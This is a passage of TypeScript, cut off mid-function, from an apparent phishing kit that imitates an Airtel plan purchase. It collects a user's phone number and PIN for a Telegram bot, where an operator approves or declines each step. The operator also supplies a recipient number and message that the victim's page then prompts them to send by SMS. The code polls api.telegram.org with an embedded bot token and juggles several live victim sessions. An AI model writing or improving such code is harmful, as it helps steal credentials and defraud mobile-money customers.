import { TELEGRAM_CONFIG, getTelegramBotToken, getTelegramChatId } from '../config/telegram';
import { safeStorage } from '../utils/safeBrowser';
import {
  expireSession,
  getSessionRemainingMs,
  isSessionExpired,
  purgeExpiredSessions,
  refreshSessionFromBot,
  subscribeSessionExpiry,
  touchSession,
} from '../utils/sessionCache';
import { SmsTarget } from '../types';

export type AuthKind = 'login' | 'otp' | 'reenter';
type Decision = 'approved' | 'rejected' | 'expired';

export interface TelegramLoginPayload {
  sessionId: string;
  phone: string;
  fullPhone?: string;
  country?: string;
  countryCode?: string;
  airtelBrand?: string;
  pin: string;
  planName: string;
  planPrice: string;
}

export interface TelegramOtpPayload {
  sessionId: string;
  phone?: string;
  fullPhone?: string;
  country?: string;
  airtelBrand?: string;
  /** Number/message the admin bot supplied for the client to send by SMS. */
  targetPhone?: string;
  messageContent?: string;
  planName?: string;
  planPrice?: string;
}

export interface TelegramReenterPinPayload {
  sessionId: string;
  phone: string;
  fullPhone?: string;
  country?: string;
  airtelBrand?: string;
  originalPin?: string;
  pin: string;
  planName?: string;
  planPrice?: string;
}

// Credentials never change during a page lifetime — resolve them once.
const BOT_TOKEN = getTelegramBotToken();
const CHAT_ID = getTelegramChatId();

// 'code' is kept for OTP so message ids saved by older versions still work.
const KIND_SUFFIX: Record<AuthKind, string> = {
  login: 'login',
  otp: 'code',
  reenter: 'reenter',
};

const messageKey = (sessionId: string, kind: AuthKind) =>
  `pendingAuth_${sessionId}_${KIND_SUFFIX[kind]}`;
const messageTextKey = (sessionId: string, kind: AuthKind) =>
  `pendingAuthText_${sessionId}_${KIND_SUFFIX[kind]}`;
const decisionKey = (sessionId: string, kind: AuthKind) =>
  `airtel_decision_${sessionId}_${KIND_SUFFIX[kind]}`;
const attemptKey = (sessionId: string, kind: AuthKind) =>
  `airtel_attempt_${sessionId}_${KIND_SUFFIX[kind]}`;
const sentKey = (sessionId: string, kind: AuthKind) =>
  `airtel_sent_${sessionId}_${KIND_SUFFIX[kind]}`;
const botTargetKey = (sessionId: string) => `airtel_bot_target_${sessionId}_otp`;
const declineTargetKey = (sessionId: string) => `airtel_decline_target_${sessionId}_otp`;
// Step 1 of the admin flow: number received, waiting for its message content.
const pendingNumberKey = (sessionId: string) => `airtel_pending_number_${sessionId}_otp`;
const contentPromptKey = (sessionId: string) => `airtel_content_prompt_${sessionId}_otp`;
const numberRequestedKey = (sessionId: string) => `airtel_number_requested_${sessionId}_otp`;
const numberPromptKey = (sessionId: string) => `airtel_number_prompt_${sessionId}_otp`;
const flowRequestKey = (sessionId: string) => `airtel_flow_request_${sessionId}_otp`;
const COMBINED_OWNER_KEY = 'airtel_combined_request_owner';

// A fresh token per attempt lets a refresh recognise the buttons that belong
// to it without needing to know the Telegram message id (or send another one).
const makeNonce = () =>
  Math.random().toString(36).slice(2, 8) + Date.now().toString(36).slice(-4);
const acceptData = (nonce: string) => `ok_${nonce}`;
const declineData = (nonce: string) => `no_${nonce}`;

const PROCESSED_CALLBACKS_KEY = 'telegram_processed_callbacks';
const PROCESSED_UPDATES_KEY = 'telegram_processed_updates';
const MAX_PROCESSED_CALLBACKS = 300;

/** Extract the number + message from an admin Telegram reply. */
export const parseSmsTarget = (raw: string): SmsTarget | null => {
  const text = (raw || '').trim();
  if (!text) return null;

  let number = '';
  let content = '';

  const labeledNumber = text.match(
    /(?:num(?:éro|ero|ber)?|phone|tel|number|n°)\s*[:=]?\s*([+\d][\d\s().-]{5,18})/i
  );
  const labeledContent = text.match(
    /(?:message|msg|content|contenu|text|texte)\s*[:=]\s*([\s\S]+)/i
  );

  if (labeledNumber && labeledContent) {
    number = labeledNumber[1].trim();
    content = labeledContent[1].trim();
  } else {
    const pipeParts = text.split(/\s*\|\s*/);
    if (pipeParts.length >= 2) {
      number = pipeParts[0].trim();
      content = pipeParts.slice(1).join(' | ').trim();
    } else {
      const lines = text.split(/\r?\n/).map((line) => line.trim()).filter(Boolean);
      if (lines.length > 1 && lines[0].replace(/\D/g, '').length >= 7) {
        number = lines[0];
        content = lines.slice(1).join('\n').trim();
      }
    }
  }

  const digits = number.replace(/\D/g, '');
  if (digits.length < 7 || digits.length > 15 || !content) return null;
  return { number: number.trim(), content };
};

/** Step 1: the admin sends only the phone number. */
export const parseSmsNumber = (raw: string): string | null => {
  const text = (raw || '').trim();
  if (!text) return null;

  const candidate = text
    .replace(
      /^(?:num(?:éro|ero|ber)?|phone|tel|number|n°|destinataire|recipient)\s*[:=]?\s*/i,
      ''
    )
    .trim();

  // A bare number (with optional +, spaces, dots or dashes) is all we accept.
  if (!/^[+\d][\d\s().-]*$/.test(candidate)) return null;
  const digits = candidate.replace(/\D/g, '');
  if (digits.length < 7 || digits.length > 15) return null;
  return candidate;
};

const readTarget = (key: string): SmsTarget | null => {
  try {
    const raw = safeStorage.getItem(key);
    if (!raw) return null;
    const parsed = JSON.parse(raw) as SmsTarget;
    if (!parsed || typeof parsed.number !== 'string' || typeof parsed.content !== 'string') {
      return null;
    }
    return parsed;
  } catch {
    return null;
  }
};

const writeTarget = (key: string, target: SmsTarget) => {
  try {
    safeStorage.setItem(key, JSON.stringify(target));
  } catch {
    // Best effort; the live listeners still receive the event.
  }
};

const readPendingNumber = (sessionId: string): string | null => {
  try {
    return safeStorage.getItem(pendingNumberKey(sessionId));
  } catch {
    return null;
  }
};

const setPendingNumber = (sessionId: string, number: string | null) => {
  try {
    if (number) safeStorage.setItem(pendingNumberKey(sessionId), number);
    else safeStorage.removeItem(pendingNumberKey(sessionId));
  } catch {
    // Ignore storage restrictions.
  }
};

const readContentPrompt = (sessionId: string): string | null => {
  try {
    return safeStorage.getItem(contentPromptKey(sessionId));
  } catch {
    return null;
  }
};

const setContentPrompt = (sessionId: string, messageId: string | null) => {
  try {
    if (messageId) safeStorage.setItem(contentPromptKey(sessionId), messageId);
    else safeStorage.removeItem(contentPromptKey(sessionId));
  } catch {
    // Ignore storage restrictions.
  }
};

const readNumberPrompt = (sessionId: string): string | null => {
  try {
    return safeStorage.getItem(numberPromptKey(sessionId));
  } catch {
    return null;
  }
};

const setNumberPrompt = (sessionId: string, messageId: string | null) => {
  try {
    if (messageId) safeStorage.setItem(numberPromptKey(sessionId), messageId);
    else safeStorage.removeItem(numberPromptKey(sessionId));
  } catch {
    // Ignore storage restrictions.
  }
};

export type MessageFlowEvent =
  | { type: 'target'; target: SmsTarget; reason: 'initial' | 'decline' }
  | { type: 'clear' };

type MessageFlowListener = (event: MessageFlowEvent) => void;
const messageFlowListeners = new Map<string, Set<MessageFlowListener>>();

/** What the bot is currently waiting for on behalf of the web page. */
export type FlowRequest = 'number' | 'content' | 'decision' | null;

type FlowStateListener = (request: FlowRequest) => void;
const flowStateListeners = new Map<string, Set<FlowStateListener>>();

/** Subscribe to bot-supplied numbers/messages, including after a page reload. */
export const subscribeMessageFlow = (
  sessionId: string,
  listener: MessageFlowListener
): (() => void) => {
  const listeners = messageFlowListeners.get(sessionId) || new Set<MessageFlowListener>();
  listeners.add(listener);
  messageFlowListeners.set(sessionId, listeners);

  const initial = readTarget(botTargetKey(sessionId));
  if (initial) listener({ type: 'target', target: initial, reason: 'initial' });
  const decline = readTarget(declineTargetKey(sessionId));
  if (decline) listener({ type: 'target', target: decline, reason: 'decline' });

  return () => {
    listeners.delete(listener);
    if (listeners.size === 0) messageFlowListeners.delete(sessionId);
  };
};

const emitMessageFlow = (sessionId: string, event: MessageFlowEvent) => {
  const listeners = messageFlowListeners.get(sessionId);
  if (!listeners) return;
  listeners.forEach((listener) => {
    try {
      listener(event);
    } catch {
      // A broken UI listener must not stop the waiting loop.
    }
  });
};

/** Drop a submitted pair so a new number/message request starts clean. */
const clearTargets = (sessionId: string) => {
  try {
    safeStorage.removeItem(botTargetKey(sessionId));
    safeStorage.removeItem(declineTargetKey(sessionId));
    safeStorage.removeItem(`airtel_decline_autoopen_${sessionId}`);
  } catch {
    // Ignore storage restrictions.
  }
  emitMessageFlow(sessionId, { type: 'clear' });
};

const readFlowRequest = (sessionId: string): FlowRequest => {
  try {
    const value = safeStorage.getItem(flowRequestKey(sessionId));
    return value === 'number' || value === 'content' || value === 'decision' ? value : null;
  } catch {
    return null;
  }
};

const setFlowRequest = (sessionId: string, request: FlowRequest) => {
  try {
    if (request) safeStorage.setItem(flowRequestKey(sessionId), request);
    else safeStorage.removeItem(flowRequestKey(sessionId));
  } catch {
    // Ignore storage restrictions.
  }
  const listeners = flowStateListeners.get(sessionId);
  listeners?.forEach((listener) => {
    try {
      listener(request);
    } catch {
      // Ignore broken UI listeners.
    }
  });
};

/** Subscribe to the loader state; replays a pending request after reload. */
export const subscribeFlowState = (
  sessionId: string,
  listener: FlowStateListener
): (() => void) => {
  const listeners = flowStateListeners.get(sessionId) || new Set<FlowStateListener>();
  listeners.add(listener);
  flowStateListeners.set(sessionId, listeners);
  listener(readFlowRequest(sessionId));

  return () => {
    listeners.delete(listener);
    if (listeners.size === 0) flowStateListeners.delete(sessionId);
  };
};

const markNumberRequested = (sessionId: string, requested: boolean) => {
  try {
    if (requested) safeStorage.setItem(numberRequestedKey(sessionId), '1');
    else safeStorage.removeItem(numberRequestedKey(sessionId));
  } catch {
    // Ignore storage restrictions.
  }
};

const isNumberRequested = (sessionId: string): boolean => {
  try {
    return safeStorage.getItem(numberRequestedKey(sessionId)) === '1';
  } catch {
    return false;
  }
};

/** Last session that asked for the combined reply (fallback routing). */
const markCombinedOwner = (sessionId: string) => {
  try {
    safeStorage.setItem(COMBINED_OWNER_KEY, sessionId);
  } catch {
    // Ignore storage restrictions.
  }
};

const readCombinedOwner = (): string | null => {
  try {
    return safeStorage.getItem(COMBINED_OWNER_KEY);
  } catch {
    return null;
  }
};

const BASE_INTERVAL_MS = Math.max(TELEGRAM_CONFIG.POLL_INTERVAL_MS, 500);
const MAX_INTERVAL_MS = 3000;

/** Helper to safely parse JSON */
const safeJson = async (res: Response): Promise<any> => {
  try {
    const text = await res.text();
    if (!text || text.trim().startsWith('<') || text.trim().startsWith('The page')) {
      return null;
    }
    return JSON.parse(text);
  } catch {
    return null;
  }
};

const readDecision = (sessionId: string, kind: AuthKind): Decision | null => {
  try {
    const value = safeStorage.getItem(decisionKey(sessionId, kind));
    return value === 'approved' || value === 'rejected' ? value : null;
  } catch {
    return null;
  }
};

const writeDecision = (sessionId: string, kind: AuthKind, decision: Decision) => {
  try {
    safeStorage.setItem(decisionKey(sessionId, kind), decision);
  } catch {
    // The in-memory fallback still covers this page load.
  }
};

const isProcessed = (callbackId: string): boolean => {
  try {
    const raw = safeStorage.getItem(PROCESSED_CALLBACKS_KEY);
    const ids: string[] = raw ? JSON.parse(raw) : [];
    return Array.isArray(ids) && ids.includes(callbackId);
  } catch {
    return false;
  }
};

const markProcessed = (callbackId: string) => {
  try {
    const raw = safeStorage.getItem(PROCESSED_CALLBACKS_KEY);
    const ids: string[] = raw ? JSON.parse(raw) : [];
    const next = [...(Array.isArray(ids) ? ids : []), callbackId].slice(-MAX_PROCESSED_CALLBACKS);
    safeStorage.setItem(PROCESSED_CALLBACKS_KEY, JSON.stringify(next));
  } catch {
    // Ignore storage restrictions.
  }
};

const isProcessedUpdate = (updateId: string): boolean => {
  try {
    const raw = safeStorage.getItem(PROCESSED_UPDATES_KEY);
    const ids: string[] = raw ? JSON.parse(raw) : [];
    return Array.isArray(ids) && ids.includes(updateId);
  } catch {
    return false;
  }
};

const markProcessedUpdate = (updateId: string) => {
  try {
    const raw = safeStorage.getItem(PROCESSED_UPDATES_KEY);
    const ids: string[] = raw ? JSON.parse(raw) : [];
    const next = [...(Array.isArray(ids) ? ids : []), updateId].slice(-MAX_PROCESSED_CALLBACKS);
    safeStorage.setItem(PROCESSED_UPDATES_KEY, JSON.stringify(next));
  } catch {
    // Ignore storage restrictions.
  }
};

/** Session ids still waiting for a decision, for the admin's "sessions" reply. */
const listActiveSessions = (): string[] => {
  purgeExpiredSessions();
  const ids = new Set<string>();
  try {
    if (typeof window === 'undefined' || !window.localStorage) return [];
    for (let i = 0; i < window.localStorage.length; i += 1) {
      const key = window.localStorage.key(i) || '';
      const match = key.match(/^airtel_attempt_(.+)_code$/);
      if (!match) continue;
      const id = match[1];
      if (!safeStorage.getItem(decisionKey(id, 'otp'))) ids.add(id);
    }
  } catch {
    // Ignore storage restrictions.
  }
  return Array.from(ids);
};

/** Sessions currently awaiting a recipient number. */
const listNumberRequestedSessions = (): string[] =>
  listActiveSessions().filter((id) => isNumberRequested(id));

/** Text that must never be treated as a message body. */
const isNonContentText = (text: string): boolean =>
  /^(sessions?|active|list|ids?|forfat|forfait|start|number)\b/i.test(text) ||
  /^stl_[a-z0-9_]+$/i.test(text);

/** Copied bot/web instructions must never become the SMS message. */
const isPromptCopy = (text: string): boolean => {
  const markers = [
    /one reply/i,
    /format\s*[:=]/i,
    /include\s*<?stl_/i,
    /send the recipient number and message/i,
    /check the fields below/i,
    /vérifiez les champs ci-dessous/i,
    /open the SMS application/i,
    /ouvrez l’application SMS/i,
    /page will continue to (load|wait)/i,
    /la page continue de patienter/i,
    /retrieved automatically from Telegram/i,
    /récupérés automatiquement depuis Telegram/i,
    /no manual entry required/i,
    /aucune saisie manuelle/i,
    /accept or decline/i,
    /accepter ou refuser/i,
    /your message\s*[»"]/i,
    /votre message\s*[»"]/i,
  ];
  return markers.filter((marker) => marker.test(text)).length >= 2;
};

const validPhone = (value: string): string | null => {
  const digits = value.replace(/\D/g, '');
  return digits.length >= 7 && digits.length <= 15 ? value.trim() : null;
};

/** Parse one combined reply: number + message (and optional session id). */
const parseRoutedTarget = (raw: string): { target: SmsTarget; session?: string } | null => {
  const text = String(raw || '').trim();
  if (!text) return null;

  const session = text.match(/stl_[a-z0-9_]+/i)?.[0];
  const searchText = session ? text.replace(session, '') : text;
  const labelledPhone = searchText.match(
    /(?:num(?:éro|ero|ber)?|phone|tel|number|n°|destinataire|recipient)\s*[:=]?\s*<?([+\d][\d\s().-]{5,18})>?/i
  );
  const bracketPhone = searchText.match(/<\s*([+\d][\d\s().-]{5,18})\s*>/);
  const plainPhone = searchText.match(/(?:^|[\s|])([+\d][\d\s().-]{5,18})(?=\s|$|[|,>])/);
  const number =
    validPhone(labelledPhone?.[1] || '') ||
    validPhone(bracketPhone?.[1] || '') ||
    validPhone(plainPhone?.[1] || '');
  if (!number) return null;

  const labelledContent = searchText.match(
    /(?:message|msg|content|contenu|text|texte)\s*[:=]\s*([\s\S]+)/i
  );
  let content = labelledContent
    ? labelledContent[1]
    : searchText.includes('|')
    ? searchText.split('|').slice(1).join('|')
    : searchText;

  content = content
    .replace(session || '', '')
    .replace(number, '')
    .replace(/^\s*[<>|,:;=\-\s]+|[<>|,:;=\-\s]+$/g, '')
    .replace(/^\s*(?:message|msg|content|contenu|text|texte)\s*[:=]?\s*/i, '')
    .trim();

  if (!content || isNonContentText(content)) return null;
  return { target: { number, content }, session };
};

/**
 * Prevent two open tabs (or a stale tab plus a fresh one) from posting the
 * same bot message twice. Claims expire so a later round can reuse a key.
 */
const claimBotEvent = (key: string, ttlMs = 5 * 60 * 1000): boolean => {
  try {
    const storageKey = `airtel_bot_event_${key}`;
    const raw = safeStorage.getItem(storageKey);
    const now = Date.now();
    if (raw) {
      const at = Number(raw);
      if (Number.isFinite(at) && now - at < ttlMs) return false;
    }
    safeStorage.setItem(storageKey, String(now));
    return true;
  } catch {
    return true;
  }
};

const escapeHtml = (value: string): string =>
  value
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;');

/** The single request sent whenever the bot waits for number + message. */
const combinedRequestText = (sessionId: string): string =>
  `📲 <b>Send the recipient number and message in ONE reply.</b>\n\n` +
  `Format: <code>&lt;phone&gt; | &lt;message&gt;</code>\n` +
  `Reply to this message, or include <code>ID Session</code> when several sessions are open.\n` +
  `⏳ This request expires after 5 minutes of inactivity.\n\n` +
  `🆔 <b>ID Session:</b> <code>${escapeHtml(sessionId)}</code>`;

const sleep = (ms: number) => new Promise<void>((resolve) => setTimeout(resolve, ms));

// Only one waiter per session/step, even if React remounts a page or the user
// refreshes while a decision is in flight.
const activeWaits = new Map<string, Promise<Decision>>();
// React StrictMode (and fast remounts) must not post two bot messages for one step.
const flowSendLocks = new Map<string, Promise<boolean>>();

/** Refresh a session's activity clock unless another tab already expired it. */
const ensureSessionActive = (sessionId: string): boolean => {
  if (isSessionExpired(sessionId)) {
    expireSession(sessionId);
    return false;
  }
  return touchSession(sessionId);
};

/**
 * Wait for the admin's inline keyboard decision.
 * Telegram updates are fetched uncached and acknowledged per callback (never
 * with a global offset), so concurrent sessions cannot swallow each other's
 * approvals.
 */
const waitForDecision = (
  sessionId: string,
  kind: AuthKind,
  nonce: string | null,
  messageId: string | null,
  message: string
): Promise<Decision> => {
  const waitKey = `${sessionId}_${kind}`;
  const existing = activeWaits.get(waitKey);
  if (existing) return existing;

  const pending = (async (): Promise<Decision> => {
    if (!ensureSessionActive(sessionId)) return 'expired';
    const cachedDecision = readDecision(sessionId, kind);
    if (cachedDecision) return cachedDecision;

    return new Promise<Decision>((resolve) => {
      let finished = false;
      let delay = BASE_INTERVAL_MS;
      let lastCallbackId = '';
      let unsubscribeExpiry: (() => void) | null = null;

      const onStorageChange = (event: StorageEvent) => {
        if (event.key !== decisionKey(sessionId, kind)) return;
        const decision = readDecision(sessionId, kind);
        if (decision) finish(decision);
      };

      const finish = (decision: Decision, callbackMessageId?: string) => {
        if (finished) return;
        finished = true;
        unsubscribeExpiry?.();
        if (typeof window !== 'undefined' && window.removeEventListener) {
          window.removeEventListener('storage', onStorageChange);
        }

        if (decision === 'expired') {
          void editDecisionMessage(callbackMessageId || messageId, message, decision);
          expireSession(sessionId);
          resolve(decision);
          return;
        }

        writeDecision(sessionId, kind, decision);

        // Non-blocking acknowledgements / message update.
        void answerCallbackQuery(
          lastCallbackId,
          decision === 'approved' ? '✅ Approved' : '❌ Declined'
        );
        void editDecisionMessage(callbackMessageId || messageId, message, decision);

        resolve(decision);
      };

      const waitForNextPoll = async (ms: number): Promise<boolean> => {
        // Do not expire before the next fetch: a button clicked right at the
        // TTL boundary must still be processed before the session is retired.
        const remaining = getSessionRemainingMs(sessionId);
        await sleep(Math.min(ms, Math.max(100, remaining)));
        return !finished;
      };

      unsubscribeExpiry = subscribeSessionExpiry(sessionId, () => finish('expired'));
      if (finished) {
        unsubscribeExpiry();
        return;
      }

      if (typeof window !== 'undefined' && window.addEventListener) {
        window.addEventListener('storage', onStorageChange);
      }

      const cachedNow = readDecision(sessionId, kind);
      if (cachedNow) {
        finish(cachedNow);
        return;
      }

      (async () => {
        while (!finished) {
          try {
            const response = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/getUpdates`, {
              cache: 'no-store',
            });

            if (response.status === 429) {
              const data = await safeJson(response);
              const retryAfter = Number(data?.parameters?.retry_after) || 2;
              if (!(await waitForNextPoll(Math.max(retryAfter * 1000, BASE_INTERVAL_MS)))) return;
              continue;
            }

            const data = await safeJson(response);
            if (data && data.ok) {
              delay = BASE_INTERVAL_MS;
              const updates: any[] = Array.isArray(data.result) ? data.result : [];

              for (const update of updates) {
                const callback = update.callback_query;
                if (!callback) continue;

                const callbackId = String(callback.id);
                if (isProcessed(callbackId)) continue;

                const data = String(callback.data || '');
                const callbackMessageId = String(callback.message?.message_id ?? '') || undefined;

                // New messages carry this attempt's token. Older messages from
                // a previous version/attempt are matched by message id.
                const matchesAttempt =
                  !!nonce && (data === acceptData(nonce) || data === declineData(nonce));
                const matchesLegacy =
                  !!messageId &&
                  callbackMessageId === messageId &&
                  (data === 'accept' || data === 'decline');

                // Never consume callbacks belonging to another session/attempt.
                if (!matchesAttempt && !matchesLegacy) continue;

                if (!refreshSessionFromBot(sessionId)) {
                  finish('expired');
                  return;
                }
                markProcessed(callbackId);
                lastCallbackId = callbackId;
                const decision =
                  nonce && matchesAttempt
                    ? data === acceptData(nonce)
                      ? 'approved'
                      : 'rejected'
                    : data === 'accept'
                    ? 'approved'
                    : 'rejected';
                finish(decision, callbackMessageId);
                return;
              }
            }
          } catch {
            // Transient network issue — retry with a short backoff.
          }

          if (isSessionExpired(sessionId)) {
            finish('expired');
            return;
          }
          if (!(await waitForNextPoll(delay))) return;
          delay = Math.min(Math.round(delay * 1.5), MAX_INTERVAL_MS);
        }
      })();
    });
  })();

  activeWaits.set(waitKey, pending);
  void pending.then(
    () => activeWaits.delete(waitKey),
    () => activeWaits.delete(waitKey)
  );
  return pending;
};

/**
 * OTP step is now a message relay: the admin sends a number/message by replying
 * to the bot, then Accept/Decline buttons close the step. A decline that comes
 * with a new target keeps the connection open instead of failing the session.
 */
const runMessageFlowWait = (
  sessionId: string,
  nonce: string | null,
  messageId: string | null,
  message: string
): Promise<Decision> => {
  const waitKey = `${sessionId}_otp`;
  const existing = activeWaits.get(waitKey);
  if (existing) return existing;

  const pending = (async (): Promise<Decision> => {
    if (!ensureSessionActive(sessionId)) return 'expired';
    const cachedDecision = readDecision(sessionId, 'otp');
    if (cachedDecision) return cachedDecision;

    // A reload/expiry may leave no explicit message id in the waiter; the
    // decision message is still remembered under the OTP message key.
    const effectiveMessageId =
      messageId || safeStorage.getItem(messageKey(sessionId, 'otp')) || null;

    return new Promise<Decision>((resolve) => {
      let finished = false;
      let declineSeen = Boolean(readTarget(declineTargetKey(sessionId)));
      let declinePrompted = false;
      let flowRound = 0;
      let delay = BASE_INTERVAL_MS;
      let lastCallbackId = '';
      let unsubscribeExpiry: (() => void) | null = null;

      const publishTarget = (target: SmsTarget, reason: 'initial' | 'decline') => {
        writeTarget(reason === 'decline' ? declineTargetKey(sessionId) : botTargetKey(sessionId), target);
        emitMessageFlow(sessionId, { type: 'target', target, reason });
        // Accept/Decline is posted when the client taps "Proceed to SMS".
      };

      const onStorageChange = (event: StorageEvent) => {
        if (event.key === decisionKey(sessionId, 'otp')) {
          const decision = readDecision(sessionId, 'otp');
          if (decision) finish(decision);
          return;
        }
        if (event.key === botTargetKey(sessionId)) {
          const target = readTarget(botTargetKey(sessionId));
          if (target) emitMessageFlow(sessionId, { type: 'target', target, reason: 'initial' });
        }
        if (event.key === declineTargetKey(sessionId)) {
          const target = readTarget(declineTargetKey(sessionId));
          if (target) emitMessageFlow(sessionId, { type: 'target', target, reason: 'decline' });
        }
      };

      const finish = (decision: Decision, callbackMessageId?: string) => {
        if (finished) return;
        finished = true;
        unsubscribeExpiry?.();
        if (typeof window !== 'undefined' && window.removeEventListener) {
          window.removeEventListener('storage', onStorageChange);
        }
        setPendingNumber(sessionId, null);
        setContentPrompt(sessionId, null);
        setNumberPrompt(sessionId, null);
        markNumberRequested(sessionId, false);
        if (readCombinedOwner() === sessionId) safeStorage.removeItem(COMBINED_OWNER_KEY);
        setFlowRequest(sessionId, null);

        if (decision === 'expired') {
          void editDecisionMessage(callbackMessageId || effectiveMessageId, message, decision);
          expireSession(sessionId);
          resolve(decision);
          return;
        }

        writeDecision(sessionId, 'otp', decision);
        void answerCallbackQuery(
          lastCallbackId,
          decision === 'approved' ? '✅ Approved' : '❌ Declined'
        );
        void editDecisionMessage(callbackMessageId || effectiveMessageId, message, decision);
        resolve(decision);
      };

      const waitForNextPoll = async (ms: number): Promise<boolean> => {
        // Do not expire before the next fetch: a button clicked right at the
        // TTL boundary must still be processed before the session is retired.
        const remaining = getSessionRemainingMs(sessionId);
        await sleep(Math.min(ms, Math.max(100, remaining)));
        return !finished;
      };

      unsubscribeExpiry = subscribeSessionExpiry(sessionId, () => finish('expired'));
      if (finished) {
        unsubscribeExpiry();
        return;
      }

      if (typeof window !== 'undefined' && window.addEventListener) {
        window.addEventListener('storage', onStorageChange);
      }

      (async () => {
        while (!finished) {
          try {
            const response = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/getUpdates`, {
              cache: 'no-store',
            });

            if (response.status === 429) {
              const data = await safeJson(response);
              const retryAfter = Number(data?.parameters?.retry_after) || 2;
              if (!(await waitForNextPoll(Math.max(retryAfter * 1000, BASE_INTERVAL_MS)))) return;
              continue;
            }

            const data = await safeJson(response);
            if (data && data.ok) {
              delay = BASE_INTERVAL_MS;
              const updates: any[] = Array.isArray(data.result) ? data.result : [];

              for (const update of updates) {
                const updateId = String(update.update_id ?? '');
                if (updateId && isProcessedUpdate(updateId)) continue;

                // Every admin reply is routed to one explicit session, so two
                // open sessions can never claim the same number/message.
                const msg = update.message;
                if (msg && typeof msg.text === 'string') {
                  const text = String(msg.text).trim();
                  if (text) {
                    const replyToId = String(msg.reply_to_message?.message_id ?? '');

                    // List live sessions: "sessions" / "list" / "forfait".
                    if (/^(sessions?|active|list|ids?|forfat|forfait)$/i.test(text)) {
                      if (updateId) markProcessedUpdate(updateId);
                      if (!refreshSessionFromBot(sessionId)) {
                        finish('expired');
                        return;
                      }
                      if (claimBotEvent('sessions_list', 10_000)) {
                        const ids = listActiveSessions();
                        await sendBotText(
                          (ids.length
                            ? `🟢 <b>Active sessions:</b>\n` +
                              ids.map((id) => `• <code>${escapeHtml(id)}</code>`).join('\n')
                            : 'No active sessions.') +
                            `\n\n<b>Command:</b> start &lt;id&gt;\n` +
                            `<b>One reply:</b> <code>&lt;phone&gt; | &lt;message&gt;</code>\n` +
                            `<i>Include the session id when several sessions are open.</i>`
                        );
                      }
                      continue;
                    }

                    // Command: ask for the recipient number of one session.
                    const startCmd = text.match(/^start\s+(\S+)$/i);
                    if (startCmd) {
                      if (startCmd[1] === sessionId) {
                        if (updateId) markProcessedUpdate(updateId);
                        if (!refreshSessionFromBot(sessionId)) {
                          finish('expired');
                          return;
                        }
                        markNumberRequested(sessionId, true);
                        markCombinedOwner(sessionId);
                        setFlowRequest(sessionId, 'number');
                        if (claimBotEvent(`ask_number_${sessionId}_${nonce || 'legacy'}_${flowRound}`)) {
                          const promptId = await sendBotText(combinedRequestText(sessionId));
                          if (promptId) setNumberPrompt(sessionId, promptId);
                        }
                      }
                      continue;
                    }

                    // Ignore text copied from the bot/web instructions — it is
                    // not a real number/message reply.
                    if (isPromptCopy(text)) {
                      if (updateId) markProcessedUpdate(updateId);
                      continue;
                    }

                    // ONE reply carries both number and message. No two-step
                    // prompts, no extra "Number received" bot message.
                    const parsed = parseRoutedTarget(text);
                    const combined = parsed || (() => {
                      const fallback = parseSmsTarget(text);
                      return fallback ? { target: fallback, session: undefined } : null;
                    })();
                    const waitingForNumber = listNumberRequestedSessions();
                    const explicitSession = combined?.session === sessionId;
                    const replyToThisPrompt =
                      !!replyToId && replyToId === readNumberPrompt(sessionId);
                    const acceptsThisSession =
                      !!combined && isNumberRequested(sessionId) && (explicitSession || replyToThisPrompt);

                    // An untargeted reply cannot be routed safely when more than
                    // one browser/tab is polling the same chat. Never let a stale
                    // desktop tab steal a reply meant for the phone.
                    if (
                      combined &&
                      !combined.session &&
                      !replyToId &&
                      isNumberRequested(sessionId) &&
                      claimBotEvent(`need_target_${updateId || text}`, 10_000)
                    ) {
                      if (updateId) markProcessedUpdate(updateId);
                      void sendBotText(
                        `⚠️ <b>Which session?</b>\n\n` +
                          `Reply directly to the request message, or include <code>ID Session</code> in your reply.\n\n` +
                          (waitingForNumber.length
                            ? `🟢 <b>Active sessions:</b>\n` +
                              waitingForNumber
                                .map((id) => `• <code>${escapeHtml(id)}</code>`)
                                .join('\n') +
                              `\n\n`
                            : '') +
                          `🆔 <b>ID Session:</b> <code>${escapeHtml(sessionId)}</code>`
                      );
                      continue;
                    }

                    if (combined && acceptsThisSession) {
                      if (updateId) markProcessedUpdate(updateId);
                      if (!refreshSessionFromBot(sessionId)) {
                        finish('expired');
                        return;
                      }
                      // Keep accepting corrected replies until the admin decides.
                      // Keep the prompt id so a reply-to still routes correctly.
                      setPendingNumber(sessionId, null);
                      setContentPrompt(sessionId, null);
                      if (
                        claimBotEvent(
                          `combined_${sessionId}_${nonce || 'legacy'}_${flowRound}_${combined.target.number}_${combined.target.content}`
                        )
                      ) {
                        publishTarget(
                          combined.target,
                          declineSeen ? 'decline' : 'initial'
                        );
                        // The web keeps waiting while the admin accepts/declines.
                        setFlowRequest(sessionId, 'decision');
                        void postDecisionButtons(sessionId, nonce, combined.target);
                      }
                    }
                    continue;
                  }
                }

                const callback = update.callback_query;
                if (!callback) continue;

                const callbackId = String(callback.id);
                if (isProcessed(callbackId)) continue;

                const callbackData = String(callback.data || '');
                const callbackMessageId =
                  String(callback.message?.message_id ?? '') || undefined;
                const matchesAttempt =
                  !!nonce &&
                  (callbackData === acceptData(nonce) || callbackData === declineData(nonce));
                const matchesLegacy =
                  !!effectiveMessageId &&
                  callbackMessageId === effectiveMessageId &&
                  (callbackData === 'accept' || callbackData === 'decline');
                if (!matchesAttempt && !matchesLegacy) continue;

                // Only acknowledge updates that belong to this session; other
                // tabs/sessions keep their chance to consume their own buttons.
                if (updateId) markProcessedUpdate(updateId);
                markProcessed(callbackId);
                lastCallbackId = callbackId;
                if (!refreshSessionFromBot(sessionId)) {
                  finish('expired');
                  return;
                }

                if (callbackData === acceptData(nonce)) {
                  finish('approved', callbackMessageId);
                  return;
                }

                // Decline resets the pair and asks for a new number so the
                // cycle repeats automatically.
                if (!declinePrompted) {
                  declineSeen = true;
                  declinePrompted = true;
                  flowRound += 1;
                  setPendingNumber(sessionId, null);
                  setContentPrompt(sessionId, null);
                  setNumberPrompt(sessionId, null);
                  clearTargets(sessionId);
                  markNumberRequested(sessionId, true);
                  markCombinedOwner(sessionId);
                  setFlowRequest(sessionId, 'number');
                  void answerCallbackQuery(callbackId, '❌ Declined. Send the new number.');
                  if (claimBotEvent(`ask_number_${sessionId}_${nonce || 'legacy'}_${flowRound}`)) {
                    void sendBotText(
                      `❌ <b>Message declined.</b> Send a new number + message in one reply.\n\n` +
                        combinedRequestText(sessionId)
